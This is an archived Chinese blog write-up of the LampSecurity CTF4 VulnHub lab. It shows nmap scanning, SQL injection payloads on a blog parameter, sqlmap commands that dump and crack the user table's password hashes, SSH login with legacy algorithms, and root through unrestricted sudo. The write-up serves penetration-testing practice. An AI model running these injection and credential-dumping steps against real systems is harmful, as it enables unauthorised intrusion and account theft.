---
title: LampSecurityCTF4
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/21/lampsecurityctf4
published_at: '2026-08-21'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: LampSecurityCTF4 下载地址： https://download.…
license: 版权归原作者所有
content_hash: sha256:5f406295e05e9041b86427cf8dd153cb541f0566deb005721482ee430fe6f179
---

> **原文标题**：LampSecurityCTF4
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/21/lampsecurityctf4>
> **发布日期**：2026-08-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月21日2026年8月21日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# LampSecurityCTF4

下载地址：

```bash
https://download.vulnhub.com/lampsecurity/ctf4.zip
```

## 信息收集

查看自己的网段：

```bash
ipconfig ---> windows
ip a ---> Linux
```

之后，寻找存货主机:

```bash
sudo nmap -sn 192.168.163.1/24
```

TCP端口信息扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 -p- 192.168.163.134
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-20 17:30 +0800
Nmap scan report for 192.168.163.134
Host is up (0.0070s latency).
Not shown: 65513 filtered tcp ports (no-response), 18 filtered tcp ports (host-prohibited)
PORT    STATE  SERVICE
22/tcp  open   ssh
25/tcp  open   smtp
80/tcp  open   http
631/tcp closed ipp

Nmap done: 1 IP address (1 host up) scanned in 13.84 seconds
```

ssh，web的80端口，25一个邮件服务，虽然631关闭，但是值得了解，查询ipp:

PP服务在计算机和 IT 领域，它最常见的是指 **互联网打印协议（Internet Printing Protocol）服务**。

TCP端口详细信息扫描：

```bash
sudo nmap -sT -sC -sV -O -p22,80,9001 192.168.163.134
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sC -sV -sT -O -p22,80,9001 192.168.163.134
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-20 16:33 +0800
Nmap scan report for 192.168.163.134
Host is up (0.0016s latency).

PORT     STATE    SERVICE    VERSION
22/tcp   open     ssh        OpenSSH 4.3 (protocol 2.0)
| ssh-hostkey:
|   1024 10:4a:18:f8:97:e0:72:27:b5:a4:33:93:3d:aa:9d:ef (DSA)
|_  2048 e7:70:d3:81:00:41:b8:6e:fd:31:ae:0e:00:ea:5c:b4 (RSA)
80/tcp   open     http       Apache httpd 2.2.0 ((Fedora))
| http-robots.txt: 5 disallowed entries
|_/mail/ /restricted/ /conf/ /sql/ /admin/
|_http-server-header: Apache/2.2.0 (Fedora)
|_http-title:  Prof. Ehks
9001/tcp filtered tor-orport
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|proxy server|remote management|webcam|terminal server|WAP
Running (JUST GUESSING): Linux 2.6.X (97%), SonicWALL embedded (92%), Control4 embedded (91%), Mobotix embedded (91%), Dell iDRAC 6 (91%), Lantronix embedded (91%), Asus embedded (91%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/o:sonicwall:aventail_ex-6000 cpe:/o:dell:idrac6_firmware cpe:/h:lantronix:slc_8 cpe:/o:linux:linux_kernel:2.6.22 cpe:/h:asus:rt-n16
Aggressive OS guesses: Linux 2.6.16 - 2.6.21 (97%), Linux 2.6.8 - 2.6.30 (97%), Linux 2.6.23 (94%), Linux 2.6.13 - 2.6.32 (93%), Linux 2.6.16 (93%), Linux 2.6.16 - 2.6.25 (93%), SonicWALL Aventail EX-6000 VPN appliance (92%), Control4 HC-300 home controller or Mobotix M22 camera (91%), Linux 2.6.23 - 2.6.38 (91%), Linux 2.6.9 - 2.6.18 (91%)
No exact OS matches for host (test conditions non-ideal).

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.87 seconds
```

事实上关闭端口都被拦截或者伪造服务，但是大致知道是linux

/robots.txt /mail /restricted/ /conf/ /sql/ /admin/ 都是值得看的

robots.txt:

```bash
┌──(qingshu㉿localhost)-[~]
└─$ curl 192.168.163.134/robots.txt
User-agent: *
Disallow: /mail/
Disallow: /restricted/
Disallow: /conf/
Disallow: /sql/
Disallow: /admin/
```

限制的路径都看一下，/mail,邮件登录，基于php开源软件：

![image-20260820164247775](./images/02.webp)

/restricted/：

![image-20260820164414091](./images/03.webp)

直接要登录。

/conf —-> 500 服务错误

/sql:

![image-20260820164516226](./images/04.webp)

/admin:

![image-20260820164648375](./images/05.webp)

登录。

进行漏洞脚本扫描：

```bash
sudo nmap -script=vuln -p22,80 192.168.163.134

──(qingshu㉿localhost)-[~]
└─$ sudo nmap -script=vuln -p22,80 192.168.163.134
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-20 16:48 +0800
Nmap scan report for 192.168.163.134
Host is up (0.0020s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=192.168.163.134
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://192.168.163.134:80/
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/index.html?page=research&title=Research
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/index.html?page=search&title=Search Results
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/index.html?title=Home Page
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/index.html?page=blog&title=Blog
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/index.html?page=contact&title=Contact
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/?page=blog&title=Blog&id=7
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/?page=blog&title=Blog&id=5
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/?page=blog&title=Blog&id=6
|     Form id:
|     Form action: /index.html?page=search&title=Search Results
|
|     Path: http://192.168.163.134:80/?page=blog&title=Blog&id=2
|     Form id:
|_    Form action: /index.html?page=search&title=Search Results
|_http-trace: TRACE is enabled
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
| http-enum:
|   /admin/: Possible admin folder
|   /admin/index.php: Possible admin folder
|   /admin/login.php: Possible admin folder
|   /admin/admin.php: Possible admin folder
|   /robots.txt: Robots file
|   /icons/: Potentially interesting directory w/ listing on 'apache/2.2.0 (fedora)'
|   /images/: Potentially interesting directory w/ listing on 'apache/2.2.0 (fedora)'
|   /inc/: Potentially interesting directory w/ listing on 'apache/2.2.0 (fedora)'
|   /pages/: Potentially interesting directory w/ listing on 'apache/2.2.0 (fedora)'
|   /restricted/: Potentially interesting folder (401 Authorization Required)
|   /sql/: Potentially interesting directory w/ listing on 'apache/2.2.0 (fedora)'
|_  /usage/: Potentially interesting folder
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-slowloris-check:
|   VULNERABLE:
|   Slowloris DOS attack
|     State: LIKELY VULNERABLE
|     IDs:  CVE:CVE-2007-6750
|       Slowloris tries to keep many connections to the target web server open and hold
|       them open as long as possible.  It accomplishes this by opening connections to
|       the target web server and sending a partial request. By doing so, it starves
|       the http server's resources causing Denial Of Service.
|
|     Disclosure date: 2009-09-17
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-6750
|_      http://ha.ckers.org/slowloris/

Nmap done: 1 IP address (1 host up) scanned in 165.02 seconds
```

告知可能有csrf跨站脚本请求。

udp扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 192.168.163.134
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-20 16:32 +0800
Nmap scan report for 192.168.163.134
Host is up (0.0016s latency).
Not shown: 99 filtered udp ports (host-prohibited)
PORT    STATE  SERVICE
631/udp closed ipp

Nmap done: 1 IP address (1 host up) scanned in 108.26 seconds
```

没有可用信息。

/sql/db.sql 里的字符串：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ strings db.sql
use ehks;
create table user (user_id int not null auto_increment primary key, user_name varchar(20) not null, user_pass varchar(32) not null);
create table blog (blog_id int primary key not null auto_increment, blog_title varchar(255), blog_body text, blog_date datetime not null);
create table comment (comment_id int not null auto_increment primary key, comment_title varchar (50), comment_body text, comment_author varchar(50), comment_url varchar(50), comment_date datetime not null);
```

没有有效信息。

网站上出现两个用户名：jdurbin，sorzek，webmaster

![image-20260820165426489](./images/06.webp)

点击阅读更多：

```bash
http://192.168.163.134/index.html?page=blog&title=Blog&id=2
```

出现id = 2字样。

![image-20260820170935197](./images/07.webp)

尝试检测是否是sql注入点:

```bash
' OR 1=1# -- 返回正常数据
' OR 1=2# -- 返回空结果
```

![image-20260820171315050](./images/08.webp)

出现sql报错，提示语句报错，但是确实是sql注入在的点，同时也知道了网页路径/var/www/html

可以直接上sqlmap，但是作为练习可以尝试手动注入：

![image-20260820171935592](./images/09.webp)

id=2 and 1=1条件为真，所以显示文章，id=2 and 1=2:

![image-20260820172031415](./images/10.webp)

可以看出，查询语句大致是select * from xxx where id 这样子，而且没有过滤。

先看字段数：

```bash
id=order by 2
```

尝试了很大的数字，下面给出思路

*[图片缺失: 8952626aeb75cb6e0b70fa8715cbe1933546701453330678]*

拿sqlmap:

```bash
sudo sqlmap -u 'http://192.168.163.134/index.html?page=blog&title=Blog&id=2*' --batch

---
Parameter: #1* (URI)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: http://192.168.163.134/index.html?page=blog&title=Blog&id=2 AND 5964=5964

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: http://192.168.163.134/index.html?page=blog&title=Blog&id=2 AND (SELECT 6150 FROM (SELECT(SLEEP(5)))rsWA)

    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: http://192.168.163.134/index.html?page=blog&title=Blog&id=2 UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x717a706271,0x596d46445968574d55775557434f736b5a766a5467786a74684d6862726e54664e5846686a7a4a63,0x7162626271),NULL-- -
---
[22:06:13] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Fedora 5 (Bordeaux)
web application technology: PHP 5.1.2, Apache 2.2.0
back-end DBMS: MySQL >= 5.0.12
[22:06:13] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/192.168.163.134'

[*] ending @ 22:06:13 /2026-08-20/
```

查看数据库：

```bash
sudo sqlmap -u 'http://192.168.163.134/index.html?page=blog&title=Blog&id=2*' --batch --dbs

[22:08:52] [INFO] fetching database names
[22:08:52] [WARNING] reflective value(s) found and filtering out
available databases [6]:
[*] calendar
[*] ehks
[*] information_schema
[*] mysql
[*] roundcubemail
[*] test

sudo sqlmap -u 'http://192.168.163.134/index.html?page=blog&title=Blog&id=2*' --batch -D 'ehks' --tables

[22:12:07] [INFO] fetching tables for database: 'ehks'
[22:12:07] [WARNING] reflective value(s) found and filtering out
Database: ehks
[3 tables]
+---------+
| comment |
| user    |
| blog    |
+---------+

┌──(qingshu㉿localhost)-[~]
└─$ sudo sqlmap -u 'http://192.168.163.134/index.html?page=blog&title=Blog&id=2*' --batch -D 'ehks' -T 'user' --columns

[22:12:29] [INFO] fetching columns for table 'user' in database 'ehks'
[22:12:29] [WARNING] reflective value(s) found and filtering out
Database: ehks
Table: user
[3 columns]
+-----------+-------------+
| Column    | Type        |
+-----------+-------------+
| user_id   | int(11)     |
| user_name | varchar(20) |
| user_pass | varchar(32) |
+-----------+-------------+

┌──(qingshu㉿localhost)-[~]
└─$ sudo sqlmap -u 'http://192.168.163.134/index.html?page=blog&title=Blog&id=2*' --batch -D 'ehks' -T 'user' --columns --dump user_name,user_pass

do you want to use common password suffixes? (slow!) [y/N] N
[22:13:16] [INFO] starting dictionary-based cracking (md5_generic_passwd)
[22:13:16] [INFO] starting 12 processes
[22:13:17] [INFO] cracked password 'Homesite' for user 'pmoore'
[22:13:17] [INFO] cracked password 'Sue1978' for user 'jdurbin'
[22:13:18] [INFO] cracked password 'ilike2surf' for user 'dstevens'
[22:13:19] [INFO] cracked password 'pacman' for user 'sorzek'
[22:13:19] [INFO] cracked password 'seventysixers' for user 'achen'
[22:13:19] [INFO] cracked password 'undone1' for user 'ghighland'
Database: ehks
Table: user
[6 entries]
+---------+-----------+--------------------------------------------------+
| user_id | user_name | user_pass                                        |
+---------+-----------+--------------------------------------------------+
| 1       | dstevens  | 02e823a15a392b5aa4ff4ccb9060fa68 (ilike2surf)    |
| 2       | achen     | b46265f1e7faa3beab09db5c28739380 (seventysixers) |
| 3       | pmoore    | 8f4743c04ed8e5f39166a81f26319bb5 (Homesite)      |
| 4       | jdurbin   | 7c7bc9f465d86b8164686ebb5151a717 (Sue1978)       |
| 5       | sorzek    | 64d1f88b9b276aece4b0edcc25b7a434 (pacman)        |
| 6       | ghighland | 9f3eb3087298ff21843cc4e013cf355f (undone1)       |
+---------+-----------+--------------------------------------------------+

[22:13:20] [INFO] table 'ehks.`user`' dumped to CSV file '/root/.local/share/sqlmap/output/192.168.163.134/dump/ehks/user.csv'
[22:13:20] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/192.168.163.134'

[*] ending @ 22:13:20 /2026-08-20/
```

尝试登录ssh一手：

“`bash’
┌──(qingshu㉿localhost)-[~]
└─$ ssh [[email protected]](/cdn-cgi/l/email-protection)
Unable to negotiate with 192.168.163.134 port 22: no matching key exchange method found. Their offer: diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1

````
提示密钥交换方法不匹配，对方主机提供`diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1`这样的方法来交换密钥。原因是对象机器较为老旧或者ssh版本过低。

加上参数：

```bash
ssh -oKexAlgorithms=+diffie-hellman-group14-sha1,diffie-hellman-group-exchange-sha1,diffie-hellman-group1-sha1 [email protected] -vv

┌──(qingshu㉿localhost)-[~]
└─$ ssh -oKexAlgorithms=+diffie-hellman-group14-sha1,diffie-hellman-group-exchange-sha1,diffie-hellman-group1-sha1 [email protected] -vv
debug1: OpenSSH_10.3p1 Debian-4, OpenSSL 3.6.2 7 Apr 2026
debug1: Reading configuration data /etc/ssh/ssh_config
debug1: Reading configuration data /etc/ssh/ssh_config.d/20-systemd-ssh-proxy.conf
debug1: /etc/ssh/ssh_config line 21: Applying options for *
debug2: resolve_canonicalize: hostname 192.168.163.134 is address
debug1: Connecting to 192.168.163.134 [192.168.163.134] port 22.
debug1: Connection established.
debug1: no pubkey loaded from /home/qingshu/.ssh/id_rsa
debug1: identity file /home/qingshu/.ssh/id_rsa type -1
debug1: no identity pubkey loaded from /home/qingshu/.ssh/id_rsa
debug1: no pubkey loaded from /home/qingshu/.ssh/id_ecdsa
debug1: identity file /home/qingshu/.ssh/id_ecdsa type -1
debug1: no identity pubkey loaded from /home/qingshu/.ssh/id_ecdsa
debug1: no pubkey loaded from /home/qingshu/.ssh/id_ecdsa_sk
debug1: identity file /home/qingshu/.ssh/id_ecdsa_sk type -1
debug1: no identity pubkey loaded from /home/qingshu/.ssh/id_ecdsa_sk
debug1: no pubkey loaded from /home/qingshu/.ssh/id_ed25519
debug1: identity file /home/qingshu/.ssh/id_ed25519 type -1
debug1: no identity pubkey loaded from /home/qingshu/.ssh/id_ed25519
debug1: no pubkey loaded from /home/qingshu/.ssh/id_ed25519_sk
debug1: identity file /home/qingshu/.ssh/id_ed25519_sk type -1
debug1: no identity pubkey loaded from /home/qingshu/.ssh/id_ed25519_sk
debug1: Local version string SSH-2.0-OpenSSH_10.3p1 Debian-4
debug1: Remote protocol version 2.0, remote software version OpenSSH_4.3
debug1: compat_banner: match: OpenSSH_4.3 pat OpenSSH_2*,OpenSSH_3*,OpenSSH_4* compat 0x00000002
debug2: fd 3 setting O_NONBLOCK
debug1: Authenticating to 192.168.163.134:22 as 'dstevens'
debug1: load_hostkeys: fopen /home/qingshu/.ssh/known_hosts2: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts2: No such file or directory
debug1: SSH2_MSG_KEXINIT sent
debug1: SSH2_MSG_KEXINIT received
debug2: local client KEXINIT proposal
debug2: KEX algorithms: mlkem768x25519-sha256,sntrup761x25519-sha512,[email protected],curve25519-sha256,[email protected],ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,diffie-hellman-group14-sha1,diffie-hellman-group-exchange-sha1,diffie-hellman-group1-sha1,ext-info-c,[email protected]
debug2: host key algorithms: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],ssh-ed25519,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,[email protected],[email protected],[email protected],rsa-sha2-512,rsa-sha2-256
debug2: ciphers ctos: [email protected],[email protected],[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: ciphers stoc: [email protected],[email protected],[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: MACs ctos: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,[email protected]
debug2: compression stoc: none,[email protected]
debug2: languages ctos:
debug2: languages stoc:
debug2: first_kex_follows 0
debug2: reserved 0
debug2: peer server KEXINIT proposal
debug2: KEX algorithms: diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1
debug2: host key algorithms: ssh-rsa,ssh-dss
debug2: ciphers ctos: aes128-cbc,3des-cbc,blowfish-cbc,cast128-cbc,arcfour128,arcfour256,arcfour,aes192-cbc,aes256-cbc,[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: ciphers stoc: aes128-cbc,3des-cbc,blowfish-cbc,cast128-cbc,arcfour128,arcfour256,arcfour,aes192-cbc,aes256-cbc,[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: MACs ctos: hmac-md5,hmac-sha1,hmac-ripemd160,[email protected],hmac-sha1-96,hmac-md5-96
debug2: MACs stoc: hmac-md5,hmac-sha1,hmac-ripemd160,[email protected],hmac-sha1-96,hmac-md5-96
debug2: compression ctos: none,[email protected]
debug2: compression stoc: none,[email protected]
debug2: languages ctos:
debug2: languages stoc:
debug2: first_kex_follows 0
debug2: reserved 0
debug1: kex: algorithm: diffie-hellman-group14-sha1
debug1: kex: host key algorithm: (no match)
Unable to negotiate with 192.168.163.134 port 22: no matching host key type found. Their offer: ssh-rsa,ssh-dss
````

提示需要指定对象提供的加密方式：`ssh-rsa,ssh-dss`

```bash
ssh -oKexAlgorithms=+diffie-hellman-group14-sha1,diffie-hellman-group-exchange-sha1,diffie-hellman-group1-sha1 -oHostKeyAlgorithms=+ssh-rsa [email protected]
```

登录成功：

```bash
[email protected]'s password:
Last login: Wed Mar 11 09:45:34 2009
[dstevens@ctf4 ~]$ whoami
dstevens
[dstevens@ctf4 ~]$ hostname
ctf4.sas.upenn.edu
[dstevens@ctf4 ~]$ pwd
/home/dstevens
[dstevens@ctf4 ~]$
```

这台老靶机，肯定没有python3。

查看权限：

```bash
[dstevens@ctf4 ~]$ sudo -l
Password:
User dstevens may run the following commands on this host:
    (ALL) ALL
[dstevens@ctf4 ~]$
```

直接给所有权限。很好切换root，直接:

```bash
sudo /bin/bash
[dstevens@ctf4 ~]$ sudo /bin/bash
[root@ctf4 ~]# whoami
root
[root@ctf4 ~]# pwd
/home/dstevens
[root@ctf4 ~]# cd /root
[root@ctf4 root]# pwd
/root
[root@ctf4 root]# ls
anaconda-ks.cfg  Desktop  install.log  install.log.syslog
[root@ctf4 root]#
```

做到这里，继续回去看手工注入：

```bahs
http://192.168.163.134/index.html?page=blog&title=Blog&id=2%20order%20by%205%20--%20+
```

到6的时候：

![image-20260821090650738](./images/11.webp)

报错。

说明字段数5。

后续就是考察查询语句，这个不用多说。

## 总结

考察web渗透基本功，sql注入的识别，sqlmap的使用，ssh工具的使用。

[LampSecurityCTF4](https://grrchmy.cn/2026/08/21/lampsecurityctf4/)
<https://grrchmy.cn/2026/08/21/lampsecurityctf4/>

作者
:   清屿

发布于
:   2026年8月21日

更新于
:   2026年8月21日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
